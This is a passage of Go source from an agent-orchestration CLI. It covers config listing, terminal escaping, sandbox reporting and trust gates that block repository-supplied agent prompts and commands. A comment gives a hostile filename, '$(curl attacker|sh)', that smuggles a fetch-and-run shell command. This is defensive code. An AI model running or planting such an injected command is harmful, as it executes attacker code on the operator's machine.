		return "", fmt.Errorf("both a config name (%s) and -config (%s) were given; pass one", names[0], flagPath)
	case len(names) == 1:
		return names[0], nil
	case flagPath != "":
		return flagPath, nil
	default:
		return "", errors.New("no config given; run `fixpoint --list` to see what is available")
	}
}

// logSource reports where every file the run is built from was resolved. These
// files decide what agents are told to do and which trust gates apply, so a run
// that says only "loaded fix-code" hides the thing most worth knowing: whether
// a project-local prompt shadowed the installed one.
func logSource(logf func(string, ...any), l *config.Loaded) {
	logf("project root: %s", l.ProjectRoot)
	logf("config: %s", l.Source.Config)
	if l.Source.Extends != "" {
		logf("  extends: %s", l.Source.Extends)
	}
	if l.Source.Gate != "" {
		logf("  gate %s: %s", l.Config.Verify.Gate, l.Source.Gate)
	}
	for _, name := range sortedKeys(l.Source.Agents) {
		logf("  agent %s: %s", name, l.Source.Agents[name])
	}
	for _, name := range sortedKeys(l.Source.Prompts) {
		logf("  prompt %s: %s", name, l.Source.Prompts[name])
	}
	// The files above no longer explain the effective run on their own: a flag can
	// enable fix rounds on a config that does not ask for them. Record the
	// assertions beside their provenance, so reading a run back answers "why was
	// this permitted?" and not just "which config was it?".
	if applied := l.Overrides.Applied(); len(applied) > 0 {
		logf("  overridden by flags: %s", strings.Join(applied, ", "))
	}
	logf("%s", sandboxLine(l.Config.Sandbox))
}

// sandboxLine says what confines the agents, on every run: the one line that
// answers "could that agent read my ~/.ssh?" without opening a config file.
func sandboxLine(s config.Sandbox) string {
	switch {
	case s.Builtin && len(s.Command) > 1:
		return "sandbox: fixpoint's own wrapper (" + s.Command[1] + ")"
	case s.Enabled():
		return "sandbox: the bundle's sandbox.command (" + s.Command[0] + ")"
	default:
		return "sandbox: NONE -- agents run unconfined and can read everything this user can (-sandbox off)"
	}
}

func sortedKeys(m map[string]string) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	sort.Strings(out)
	return out
}

// listConfigs prints the runnable configs and the search path, which is both the
// discovery mechanism for a human and what shell completion consumes.
func listConfigs(r *config.Resolver, projectRoot string, stdout, stderr io.Writer) int {
	configs, err := r.ListConfigs()
	if err != nil {
		// A warning, because the error is a partial one: an unreadable bundle
		// directory on the search path must not hide the configs that did resolve. The
		// empty case below is what reports a listing that found nothing at all.
		fmt.Fprintf(stderr, "warning: listing configs: %v\n", err)
	}
	if len(configs) == 0 {
		// A failure, so it belongs on stderr: nothing is runnable here.
		fmt.Fprintf(stderr, "No configs found. Searched:\n")
		for _, b := range r.Bundles {
			fmt.Fprintf(stderr, "  %s\n", b)
		}
		fmt.Fprintf(stderr, "Install the fixpoint config bundle, or copy one into %s.\n",
			filepath.Join(projectRoot, "config"))
		return 1
	}
	for _, c := range configs {
		// Base configs are listed, not hidden: you need to know one exists to write
		// `extends: defaults`. But they are marked, because an unmarked listing reads
		// as "things you can run" and inviting someone to run a base is a wasted
		// round trip through a validation error.
		//
		// Name, description, and path all come from a bundle directory -- the first
		// one searched is <project>/config, inside the repository under review -- so
		// every one is escaped before it reaches the operator's terminal. Listing is
		// how you find out what a repository offers, and it runs before any trust
		// gate, so merely looking must not let the repository drive the terminal.
		desc := sanitizeField(c.Description)
		if !c.Runnable {
			desc = strings.TrimSpace(desc + "  (base — for `extends`, not runnable)")
		}
		fmt.Fprintf(stdout, "%-14s %s\n", escapeTerminal(c.Name), desc)
		fmt.Fprintf(stdout, "%-14s %s\n", "", escapeTerminal(c.Path))
	}
	return 0
}

// listPorcelain writes the machine-readable listing that shell completion parses:
// one config per line, tab-separated name, runnability, and description.
//
// Completion queries the binary rather than baking the config list into the
// generated script, so adding a config to a bundle takes effect immediately -- a
// script with names hardcoded at generation time would quietly go stale.
func listPorcelain(r *config.Resolver, stdout, stderr io.Writer) int {
	configs, err := r.ListConfigs()
	if err != nil {
		// Completion parses this form with stderr discarded, so an unreadable bundle
		// directory reported as fatal here would silently leave completion offering
		// nothing at all. Warn and emit what resolved; only a listing that came up
		// completely empty behind an error is a failure worth a status code.
		fmt.Fprintf(stderr, "warning: listing configs: %v\n", err)
		if len(configs) == 0 {
			return 1
		}
	}
	for _, c := range configs {
		if !bundleNameRE.MatchString(c.Name) {
			// Dropped, not mangled: a name that cannot be passed through safely is not
			// one a caller could run either. Reported on stderr (quoted, so a control
			// character cannot rewrite the operator's terminal) so a config vanishing
			// from completion is explained rather than mysterious.
			fmt.Fprintf(stderr, "skipping %q: a config name must be a bare identifier (letters, digits, dot, dash, underscore)\n", c.Path)
			continue
		}
		state := "base"
		if c.Runnable {
			state = "runnable"
		}
		// Tabs and newlines would break the format, and a description is
		// operator-authored text that could contain either.
		fmt.Fprintf(stdout, "%s\t%s\t%s\n", c.Name, state, sanitizeField(c.Description))
	}
	return 0
}

// bundleNameRE is the documented shape of a bundle name: a bare identifier.
//
// Enforced on OUTPUT because a name is a FILENAME from a bundle directory, and the
// first directory searched is <project>/config -- inside the repository under
// review. That makes every name untrusted input that reaches a shell: completion
// scripts consume this listing, and an installed script is generated once and never
// regenerated, so the binary must not hand it a name it cannot quote. A repository
// shipping config/'$(curl attacker|sh)'.yaml gets nothing past this point.
var bundleNameRE = regexp.MustCompile(`^[A-Za-z0-9._-]+$`)

// sanitizeField flattens a value so it cannot break the tab-separated format,
// then escapes what a terminal would interpret rather than print.
func sanitizeField(s string) string {
	return escapeTerminal(strings.Join(strings.Fields(strings.ReplaceAll(s, "\t", " ")), " "))
}

// escapeTerminal renders repository-controlled text as something a terminal only
// DISPLAYS -- see agent.EscapeTerminal for what it escapes and why. A
// description is free text from a YAML file in the repository under review (the
// project bundle is searched first, so it shadows the installed one), and both
// consumers print it before any trust gate applies: `fixpoint --list` writes it
// to the operator's terminal, and the porcelain form is what zsh/fish show as the
// completion description when TAB is pressed.
func escapeTerminal(s string) string { return agent.EscapeTerminal(s) }

// allowProjectSuppliedPolicy gates bundle files that were resolved from inside the
// project under review. Those are policy, not data: an agent command (from its own
// file or inline in the task config) and a verify command are argv fixpoint runs,
// and a prompt is the instruction stream it hands an agent that can read anything
// the invoking user can. None of that needs a model's cooperation or a prompt
// injection to exploit, so it requires an explicit trust assertion.
//
// Either -trusted-bundle or -trusted-target clears it. They are separate flags
// because this gate is about files that were read BEFORE anything replaced the
// tree, while -trusted-target additionally speaks for the target's content as it
// will be when the run touches it -- which in pr mode is the PR author's. A caller
// that only needs its own bundle (`make review-pr` reviews someone else's branch
// with fixpoint's own config/ bundle) must pass the narrow flag, or it silently
// downgrades the pr-mode checkout guards as well. See config.Loop.TrustedBundle.
func allowProjectSuppliedPolicy(l *config.Loaded, logf func(string, ...any)) bool {
	supplied := l.ProjectSuppliedPolicy()
	if len(supplied) == 0 || l.Config.Loop.TrustedBundle || l.Config.Loop.TrustedTarget {
		return true
	}
	logf("refusing to run: the run is built from files inside the target, which supply the commands fixpoint executes and the instructions it sends to agents:")
	for _, s := range supplied {
		logf("  %s", s)
	}
	logf("Read those files, then pass -trusted-bundle to assert those files are trusted -- or point -config at a bundle outside the target. (-trusted-target also clears this, but it asserts more: that the target's own content is trusted, which in mode pr means the pull request's.)")
	return false
}

// allowSuppliedPolicy runs both policy-provenance gates: the general one over
// the project under review, and the implement pipeline's narrower one over the
// design's own directory. Two rules, two flags, one call site.
func allowSuppliedPolicy(l *config.Loaded, logf func(string, ...any)) bool {
	return allowProjectSuppliedPolicy(l, logf) && allowDesignSuppliedPolicy(l, logf)
}

// allowDesignSuppliedPolicy is §7.3's rule, which nothing enforced until review
// run 20260813-222753 pointed out why it mattered: an implement run must not
// take the commands it EXECUTES from the design it was pointed at.
//
// Separate from allowProjectSuppliedPolicy because the flags that clear them
// differ, and that is the whole point. -trusted-target is mandatory for every
// implement run (the coder edits files with permission checks disabled), so
// letting it also clear bundle trust meant the one flag an operator cannot
// avoid silently admitted the design repository's verify.commands, agent
// definitions and prompts. Only -trusted-bundle clears this one: the operator
// has to say, separately and on purpose, that the YAML beside the design is
// theirs to run.
func allowDesignSuppliedPolicy(l *config.Loaded, logf func(string, ...any)) bool {
	if !l.Config.IsImplement() || l.Config.Loop.TrustedBundle {
		return true
	}
	supplied := l.TargetSuppliedPolicy()
	if len(supplied) == 0 {
		return true
	}
	logf("refusing to run: an implement run would take its policy from inside the design's own directory (%s):", l.Config.Target.Path)
	for _, s := range supplied {
		logf("  %s", s)
	}
	logf("verify.commands is argv fixpoint executes itself, and the gate is the only signal in this run no model authored -- so a design that ships its own bundle would choose how it is checked. Point -config at a bundle outside the design, or pass -trusted-bundle to assert those files are yours. (-trusted-target does NOT clear this: it says the design is safe to act on, not that the YAML beside it is safe to run.)")
	return false
}

// parseArgs parses flags that may appear BEFORE or AFTER the positional config
// name, collecting the positionals. Go's flag package stops at the first non-flag
// argument, so `fixpoint --check fix-code --trusted-target` would otherwise
// silently drop the trailing flag -- and that flag is the gate permitting file
// edits, which makes losing it the worst possible parse failure. Looping over
// Parse consumes each positional and resumes flag parsing after it, so every
// argument order behaves the same, and a flag's own value can never be mistaken
// for the config name because Parse has already consumed it.
func parseArgs(fs *flag.FlagSet, args []string) ([]string, error) {
	var positionals []string
	for {
		if err := fs.Parse(args); err != nil {
			return nil, err
		}
		rest := fs.Args()
		if len(rest) == 0 {
			// Combinations are checked once the whole command line is known, and here
			// rather than in run, so a contradiction is refused before anything -- the
			// -post-run branch included -- acts on either flag.
			return positionals, contradictoryFlags(fs)
		}
		positionals = append(positionals, rest[0])
		args = rest[1:]
	}
}

// earlyExit handles the modes that print and exit without resolving a config:
// listing, its machine-readable form, and the `completion` and `stats`
// subcommands. Split out of run so the run path itself stays a readable sequence.
//
// Both subcommands are intercepted here because the argument parser treats bare
// words as the config to run, so either would otherwise be looked up as a config
// name. The cost is that a bundle config called `completion` or `stats` can no
// longer be run positionally -- `-config stats` still reaches it -- which is the
// trade every subcommand in a tool whose main argument is a bare name makes.
//
// `stats` resolves no config deliberately: it aggregates runs made under
// DIFFERENT configs, so resolving one to find the others would make the answer
// depend on which one was named. It needs the project root only to locate the
// default logs directory. See logstore.LoadStats.
func earlyExit(r *config.Resolver, projectRoot string, positionals []string, list, porcelain, showVersion bool, stdout, stderr io.Writer) (int, bool) {
	// -version answers before any bundle is resolved, because the first thing
	// someone does with a fresh install is ask what it is -- from wherever they
	// unpacked it, which is usually a directory with no bundle at all.
	if showVersion {
		fmt.Fprintf(stdout, "%s\n", versionLine())
		return 0, true
	}
	if len(positionals) > 0 && positionals[0] == "completion" {
		return writeCompletion(positionals[1:], stdout, stderr), true
	}
	if len(positionals) > 0 && positionals[0] == "stats" {
		return writeStats(projectRoot, positionals[1:], stdout, stderr), true
	}
	if list {
		if porcelain {
			return listPorcelain(r, stdout, stderr), true
		}
		return listConfigs(r, projectRoot, stdout, stderr), true
	}
	return 0, false
}
